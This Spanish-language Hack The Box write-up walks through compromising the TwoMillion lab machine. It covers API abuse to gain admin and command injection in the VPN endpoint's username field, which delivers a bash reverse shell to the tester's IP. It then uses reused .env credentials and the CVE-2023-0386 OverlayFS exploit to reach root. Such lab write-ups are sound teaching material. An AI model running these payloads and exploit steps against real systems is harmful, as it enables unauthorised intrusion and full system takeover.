---
title: "TwoMillion — Hack The Box Write-up"
description: "Resolución de TwoMillion: enumeración web, abuso de API, command injection y escalada local con CVE-2023-0386."
date: 2026-12-26
section: writeups
tags: [htb, twomillion, linux, nmap, api, command-injection, cve-2023-0386]
machineUrl: "https://www.hackthebox.com/machines/TwoMillion"
draft: false
---

# TwoMillion

| **Plataforma** | Hack The Box |
|---|---|
| **SO** | Linux |
| **Dificultad** | Easy |
| **IP** | `<TARGET_IP>` |

TwoMillion recrea la antigua plataforma de Hack The Box. La ruta consiste en generar un código de invitación, registrar una cuenta, abusar de una API para obtener permisos de administrador y explotar una inyección de comandos. Desde el acceso inicial se recuperan credenciales reutilizadas y se escala a `root` mediante **CVE-2023-0386**.

---

## 1. Reconocimiento

Comenzamos identificando los puertos abiertos y después enumeramos los servicios:

```bash
nmap -p- --open -Pn --min-rate 500 <TARGET_IP>
nmap -p22,80 -sVC -Pn <TARGET_IP>
```

Añadimos el dominio local:

```bash
echo "<TARGET_IP> 2million.htb" | sudo tee -a /etc/hosts
```

La web redirige a `2million.htb`. En la página de invitación revisamos el JavaScript cargado, especialmente `/js/inviteapi.min.js`, donde encontramos las rutas de la API.

**[Captura: escaneo Nmap y página principal]**

## 2. Generar el código de invitación

Consultamos las instrucciones del endpoint:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate
```

La respuesta está codificada en ROT13. Una vez descifrada, indica que debemos solicitar un código al endpoint de generación:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/generate | jq
```

El código se devuelve en Base64. Lo decodificamos directamente:

```bash
curl -s -X POST http://2million.htb/api/v1/invite/generate \
  | jq -r '.data.code' | base64 -d
```

Usamos el código para registrarnos y después iniciamos sesión.

**[Captura: código generado y registro]**

## 3. Enumeración y abuso de la API

Una vez autenticados, consultamos las rutas disponibles:

```bash
curl -s http://2million.htb/api/v1 | jq
```

Entre las rutas aparece `/api/v1/admin/settings/update`. La petición permite modificar el atributo `is_admin` de nuestra cuenta.

Comprobamos primero nuestro estado:

```bash
curl -s http://2million.htb/api/v1/admin/auth \
  -H "Cookie: PHPSESSID=<SESSION_COOKIE>" | jq
```

Actualizamos el rol enviando nuestra cookie y el correo utilizado durante el registro:

```bash
curl -s -X PUT http://2million.htb/api/v1/admin/settings/update \
  -H "Cookie: PHPSESSID=<SESSION_COOKIE>" \
  -H "Content-Type: application/json" \
  -d '{"email":"<YOUR_EMAIL>","is_admin":1}' | jq
```

Volvemos a consultar el endpoint de autenticación administrativa. Si la respuesta devuelve `"message": true`, ya tenemos permisos de administrador.

**[Captura: modificación de is_admin y comprobación de acceso admin]**

## 4. Command injection y acceso inicial

Con el rol administrativo disponible, el endpoint de generación de VPN queda accesible:

`POST /api/v1/admin/vpn/generate`

El parámetro `username` se procesa de forma insegura y permite inyectar comandos. Podemos validar el comportamiento con una prueba sencilla como `baphomet;id;` y, una vez confirmado, obtener una reverse shell usando nuestra IP de VPN y un puerto de escucha.

En nuestra máquina atacante dejamos el listener preparado:

```bash
nc -lvnp <PORT>
```

Enviamos el payload en el campo `username`, sustituyendo la IP y el puerto por los de nuestra sesión:

```bash
curl -s -X POST http://2million.htb/api/v1/admin/vpn/generate \
  -H "Cookie: PHPSESSID=<SESSION_COOKIE>" \
  -H "Content-Type: application/json" \
  --data-binary @- <<'JSON'
{"username":"baphomet;bash -c 'bash -i >& /dev/tcp/<VPN_IP>/<PORT> 0>&1';"}
JSON
```

Al recibir la conexión, comprobamos el usuario y estabilizamos la shell:

```bash
id
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

**[Captura: petición de command injection y shell como www-data]**

## 5. Credenciales y usuario admin

Buscamos el archivo de configuración de la aplicación. En esta máquina se encuentra en:

```bash
cat /var/www/html/.env
```

El archivo contiene credenciales de base de datos que, en el laboratorio, también funcionan para el usuario local `admin`. No publiques la contraseña en el write-up.

Cambiamos de usuario:

```bash
su admin
id
whoami
```

Ya como `admin`, revisamos el buzón local, donde encontramos una pista sobre una vulnerabilidad de OverlayFS/FUSE:

```bash
cat /var/mail/admin
uname -a
```

**[Captura: credenciales redactadas, cambio a admin y correo]**

## 6. Escalada a root — CVE-2023-0386

La pista del correo nos lleva a **CVE-2023-0386**, una vulnerabilidad de escalada local de privilegios relacionada con OverlayFS y FUSE.

Comprobamos la versión del kernel y preparamos el PoC en la máquina. Como referencia, puede utilizarse el repositorio:

[PoC — CVE-2023-0386](https://github.com/xkaneiki/CVE-2023-0386)

Una vez transferido y descomprimido el código, compilamos:

```bash
unzip CVE-2023-0386-master.zip
cd CVE-2023-0386-master
make all
```

La explotación requiere dos terminales dentro de la máquina. En la primera ejecutamos:

```bash
./fuse ./ovlcap/lower ./gc
```

En la segunda, desde el mismo directorio:

```bash
./exp
```

Comprobamos el resultado:

```bash
id
whoami
```

Si la explotación funciona, tendremos una shell con privilegios `root`.

**[Captura: compilación del PoC y comprobación de root]**

---

## 7. Resumen

La cadena de compromiso de TwoMillion queda así:

1. Enumeración de los servicios web y SSH.
2. Generación del código de invitación mediante la API.
3. Abuso de `is_admin` para elevar los privilegios de la cuenta.
4. Command injection en el endpoint de generación de VPN.
5. Lectura de credenciales en `.env` y acceso como `admin`.
6. Escalada local mediante CVE-2023-0386 hasta `root`.

**Flags:** `/home/admin/user.txt` · `/root/root.txt`

---

### Referencias

- [Hack The Box — TwoMillion](https://www.hackthebox.com/machines/TwoMillion)
- [CVE-2023-0386 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-0386)
- [PoC — CVE-2023-0386](https://github.com/xkaneiki/CVE-2023-0386)
- [TwoMillion — Write-up de referencia](https://ziomsec.com/writeups/hackthebox/twomillion/)
